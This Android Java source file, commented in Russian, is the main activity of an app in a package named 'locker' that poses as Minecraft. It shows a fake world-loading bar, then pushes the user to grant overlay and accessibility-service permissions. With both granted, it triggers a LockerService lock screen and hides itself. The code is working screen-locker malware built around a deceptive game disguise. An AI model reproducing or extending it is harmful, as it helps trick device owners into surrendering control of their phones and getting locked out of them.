package com.example.locker;

import android.app.Activity;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;
import android.os.Handler;
import android.provider.Settings;
import android.view.Gravity;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;

public class MainActivity extends Activity {
    private Handler handler = new Handler();
    private boolean isReturningFromSettings = false;
    private boolean isPlayClicked = false;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        showStartScreen(); // Показываем экран при запуске
    }

    // Выносим отрисовку стартового экрана в отдельный метод
    private void showStartScreen() {
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF3C8527);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("MINECRAFT");
        title.setTextSize(40);
        title.setTextColor(0xFFFFFFFF);
        title.setGravity(Gravity.CENTER);

        Button btnPlay = new Button(this);
        btnPlay.setText("ИГРАТЬ");
        btnPlay.setTextSize(20);
        
        layout.addView(title);
        layout.addView(btnPlay);
        setContentView(layout);

        btnPlay.setOnClickListener(v -> {
            if (isPlayClicked) return;
            isPlayClicked = true;
            
            layout.removeAllViews();
            TextView loadingText = new TextView(this);
            loadingText.setText("Загрузка мира... 0%");
            loadingText.setTextSize(24);
            loadingText.setTextColor(0xFFFFFFFF);
            loadingText.setGravity(Gravity.CENTER);

            ProgressBar progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
            progressBar.setMax(100);
            progressBar.setProgress(0);

            layout.addView(loadingText);
            layout.addView(progressBar);

            final int[] progress = {0};

            Runnable runnable = new Runnable() {
                @Override
                public void run() {
                    if (progress[0] < 100) {
                        progress[0] += 10;
                        progressBar.setProgress(progress[0]);
                        loadingText.setText("Загрузка мира... " + progress[0] + "%");
                        handler.postDelayed(this, 100);
                    } else {
                        loadingText.setText("Запуск...");
                        handler.postDelayed(() -> checkPermissions(), 500);
                    }
                }
            };
            handler.post(runnable);
        });
    }

    private void checkPermissions() {
        if (!Settings.canDrawOverlays(this)) {
            isReturningFromSettings = true;
            startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName())));
        } else if (!isAccessibilityServiceEnabled()) {
            isReturningFromSettings = true;
            startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
        } else {
            activateLocker();
        }
    }

    @Override
    protected void onResume() {
        super.onResume();
        
        // Если приложение вернулось из фона и локер был выключен, показываем стартовый экран
        if (!LockerService.isLocked && !isReturningFromSettings) {
            isPlayClicked = false; // Сбрасываем флаг кнопки
            showStartScreen(); // Отрисовываем экран "MINECRAFT" заново
        }

        if (isReturningFromSettings) {
            isReturningFromSettings = false;
            
            handler.postDelayed(() -> {
                if (!Settings.canDrawOverlays(MainActivity.this)) {
                    checkPermissions();
                } else if (!isAccessibilityServiceEnabled()) {
                    isReturningFromSettings = true;
                    startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
                } else {
                    activateLocker();
                }
            }, 500);
        }
    }

    private void activateLocker() {
        LockerService.isLocked = true;
        handler.postDelayed(() -> {
            if (LockerService.instance != null) {
                LockerService.instance.showLockNow();
            }
            moveTaskToBack(true);
            isPlayClicked = false;
        }, 500);
    }

    private boolean isAccessibilityServiceEnabled() {
        String service = getPackageName() + "/" + LockerService.class.getName();
        String enabledServices = Settings.Secure.getString(getContentResolver(), Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
        if (enabledServices == null) return false;
        
        String[] enabled = enabledServices.split(":");
        for (String s : enabled) {
            if (s.equalsIgnoreCase(service)) return true;
        }
        return false;
    }
}
